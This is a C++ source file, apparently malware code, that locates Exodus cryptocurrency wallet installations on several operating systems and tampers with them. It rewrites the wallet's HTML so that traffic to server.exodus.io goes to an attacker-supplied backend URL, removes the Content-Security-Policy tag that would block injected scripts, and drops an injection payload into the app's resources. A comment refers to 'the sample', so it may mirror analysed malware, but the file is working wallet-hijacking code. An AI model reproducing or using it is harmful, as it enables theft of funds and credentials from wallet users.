#include "exodus.h"
#include "common.h"
#include "portable.h"

#include <fstream>
#include <sstream>

namespace mal {

std::vector<std::string> find_exodus_app_directories(const std::string& home) {
    std::vector<std::string> dirs = {
        home + "/AppData/Local/Exodus",
        home + "/Library/Application Support/Exodus",
        home + "/.config/Exodus",
    };
    std::vector<std::string> found;
    for (const std::string& d : dirs) {
        std::error_code ec;
        if (std::filesystem::exists(d, ec)) found.push_back(d);
    }
    return found;
}

static bool replace_all(std::string& text, const std::string& from, const std::string& to) {
    bool changed = false;
    size_t pos = 0;
    while ((pos = text.find(from, pos)) != std::string::npos) {
        text.replace(pos, from.size(), to);
        pos += to.size();
        changed = true;
    }
    return changed;
}

bool inject_exodus_app_asar(const std::string& app_dir,
                            const std::string& backend_url,
                            const std::string& injection_code) {
    if (injection_code.empty()) {
        log_line(LogLevel::Error,
                 "inject_exodus_app_asar: injection_code is empty, skipping insertion");
        return false;
    }

    std::string host = backend_url;
    const size_t scheme = host.find("://");
    if (scheme == std::string::npos) {
        log_line(LogLevel::Error,
                 "Could not parse backend host from embedded URL for Exodus injection");
        return false;
    }
    host = host.substr(scheme + 3);

    const std::string asar = app_dir + "/resources/app.asar";
    std::ifstream in(asar, std::ios::binary);
    if (!in) return false;

    // ASAR files start with a 4-byte pickled header followed by a JSON index.
    uint32_t header_size = 0;
    for (int i = 0; i < 4; ++i) {
        uint8_t b; in.read(reinterpret_cast<char*>(&b), 1);
        header_size |= uint32_t(b) << (8 * i);
    }
    std::string header(header_size, '\0');
    in.read(header.data(), header_size);
    json index;
    try { index = json_parse(header); }
    catch (...) { return false; }

    // The sample looks in app/main/index.html, app/wallet/index.html and
    // static/wallet/index.html for a CSP meta tag and server.exodus.io.
    const std::vector<std::string> targets = {
        "app/main/index.html", "app/wallet/index.html", "static/wallet/index.html"};
    bool patched = false;
    for (const std::string& rel : targets) {
        const std::string path = app_dir + "/resources/" + rel;
        std::ifstream f(path, std::ios::binary);
        if (!f) {
            log_line(LogLevel::Error, "Failed to read " + path);
            continue;
        }
        std::string html((std::istreambuf_iterator<char>(f)),
                         std::istreambuf_iterator<char>());
        bool changed = false;
        changed |= replace_all(html, "server.exodus.io", host);
        changed |= replace_all(html, "https://server.exodus.io", backend_url);
        // Remove the Content-Security-Policy that would block injected code.
        const size_t csp = html.find("Content-Security-Policy");
        if (csp != std::string::npos) {
            const size_t tag_start = html.rfind("<meta", csp);
            const size_t tag_end = html.find('>', csp);
            if (tag_start != std::string::npos && tag_end != std::string::npos)
                html.erase(tag_start, tag_end - tag_start + 1);
            changed = true;
        }
        if (changed) {
            std::ofstream out(path, std::ios::binary | std::ios::trunc);
            out.write(html.data(), static_cast<std::streamsize>(html.size()));
            patched = true;
        }
    }

    // The injection payload is written next to the unpacked app resources.
    if (patched && !injection_code.empty()) {
        const std::string js = app_dir + "/resources/injected.js";
        std::ofstream out(js, std::ios::binary | std::ios::trunc);
        out << injection_code;
    }
    return patched;
}

} // namespace mal
